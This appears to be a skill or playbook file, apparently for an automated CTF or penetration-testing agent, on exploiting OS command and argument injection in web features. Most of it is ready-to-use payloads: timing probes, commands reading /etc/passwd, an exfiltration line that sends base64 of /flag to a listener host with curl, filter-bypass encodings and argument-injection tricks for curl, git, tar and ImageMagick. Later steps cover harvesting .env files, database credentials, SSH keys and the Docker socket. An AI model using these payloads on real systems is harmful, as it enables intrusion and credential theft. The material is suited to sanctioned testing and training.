---
id: web/command-injection
title: OS Command & Argument Injection
domain: web
tags: [command-injection, rce, shell, argument-injection, blind, time-based, curl, git, tar, imagemagick]
triggers: [ping, dns, lookup, convert, image, archive, backup, exec, system, shell, host, filename, command]
summary: Detect and exploit OS command injection (direct/blind) and argument injection in CLI-wrapping web features.
---
# OS Command & Argument Injection

## 1. Find Command-Wrapping Features
Ping/traceroute/nslookup, image conversion (ImageMagick), PDF/office export, archive extract, git clone, backup/restore, log viewer, diagnostic tools, hostname validation, DNS lookup.
- Test with timing first (non-destructive):
```text
127.0.0.1; sleep 3
127.0.0.1 && sleep 3
127.0.0.1 | sleep 3
127.0.0.1$(sleep 3)
127.0.0.1`sleep 3`
127.0.0.1%0asleep 3
```
- Windows: `& timeout /t 3`, `| ping -n 3 127.0.0.1`, `%0a`.
- Confirm output reflection with `; id`, `; cat /etc/passwd`, `; ls -la /`.

## 2. Blind Injection
- Time-based: `; sleep 3`, `$(sleep 3)`, `%0asleep%203` (URL-encoded).
- Out-of-band: `; curl http://<listener>/?x=$(cat /flag | base64 -w0)`, `; wget -qO- http://...`.
- Write to webroot: `; id > /var/www/html/o.txt` then `curl $T/o.txt`.
- If newlines filtered, use `${IFS}` for spaces (`;cat${IFS}/flag`), `$'\n'`, tabs (`%09`).

## 3. Filter Bypass
- Blacklisted chars (`; | & $ \` space`): use `${IFS}`, `${PATH:0:1}`, `$'\x20'`, brace expansion `{cat,/flag}`, `<` redirection (`cat</flag`), `$()`.
- Blacklisted words (`cat`, `flag`, `sh`): use wildcards (`/???/??t`, `cat` -> `c?t`), base64 (`echo Y2F0IC9mbGFn | base64 -d | sh`), `$'...'` quoting, `printf`.
- Quotes stripped: `c'a't /fl'ag'`, `cat${IFS}/fl*`.
- Space/newline blocked: use `%09`, `${IFS}`, `${IFS}$9`.
- URL encoding: single, double, and unicode fullwidth variants.

## 4. Argument Injection (no shell metacharacters)
When user input is passed as an argument to a fixed binary:
- `curl`: `--config /path`, `-o /var/www/html/o`, `-F file=@/flag`, `-H @/flag`, `-K /path`.
- `git`: `--upload-pack=cmd`, `-c core.sshCommand=cmd`, `ext::sh -c ...` (older git).
- `tar`/`zip`: `--checkpoint-action=exec=sh`, `-T /flag`, `--to-command=`.
- `rsync`: `-e 'sh -c ...'`.
- `find`: `-exec`.
- ImageMagick: MVG/SVG delegate (`fill 'url(https://...)'`), `label:@/flag` (ImageTragick).
- `grep`/`awk`/`sed` wrappers: option injection (`--include`, `-e`), file read.

## 5. Escalate & Persist Evidence
- Read `/flag`, app `.env`, DB creds, SSH keys, `/proc/self/environ`.
- Check container privileges (`id`, `cat /proc/1/cgroup`, `ls /var/run/docker.sock`).
- If RCE is blind, exfil to a file you can fetch, or encode output in timing/response.

## Pitfalls
- Avoid destructive commands (`rm`, `reboot`); stay read-only until flag is identified.
- Confirm the command actually ran (use a unique marker string in output).
- Some wrappers pass input inside quotes; break out with `"` or `'` first (`127.0.0.1"; sleep 3; #`).
- Record the exact payload and output path in `facts.jsonl`.
